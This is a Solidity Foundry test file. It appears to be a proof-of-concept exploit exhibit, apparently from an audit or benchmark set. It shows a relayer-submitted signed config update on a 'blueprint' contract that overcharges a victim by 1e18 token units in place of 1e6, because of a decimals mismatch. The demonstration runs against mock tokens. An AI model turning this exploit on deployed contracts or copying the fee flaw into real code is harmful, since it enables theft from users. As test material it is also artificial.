// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9113_L04_r2 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant RELAYER_PK = 0xB0B;
    string constant BASE64_PROPOSAL = "proposal";
    string constant SERVER_URL = "app.crestal.network";
    string constant UPDATED_CONFIG = "updatedConfig";

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address relayer = vm.addr(RELAYER_PK);

        _victim(victim);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        // Normal owner configuration: register payment token and set update cost (18-dec convention: 1e18 = 1 token)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1e18);

        // Victim gets tokens and approves blueprint for the fee
        mockToken.mint(victim, 10e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 10e18);

        // Victim creates a deployment request (cost 0) so requestID exists with status Pickup and owner victim
        bytes32 pid = keccak256("project1");
        vm.prank(victim);
        bytes32 reqID = blueprint.createAgentWithToken(pid, BASE64_PROPOSAL, workerAddress, SERVER_URL, address(mockToken));

        // Victim signs the update config digest
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, UPDATED_CONFIG, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 balBefore = mockToken.balanceOf(victim);

        // Relayer submits the signed update
        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqID, UPDATED_CONFIG, sig);

        uint256 balAfter = mockToken.balanceOf(victim);
        // Overcharge: victim paid 1e18 base units instead of intended 1e6 (1 USDC with 6 decimals)
        assertEq(balBefore - balAfter, 1e18, "victim should be overcharged 1e18 base units");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 1e18, "fee wallet should receive 1e18");
    }
}

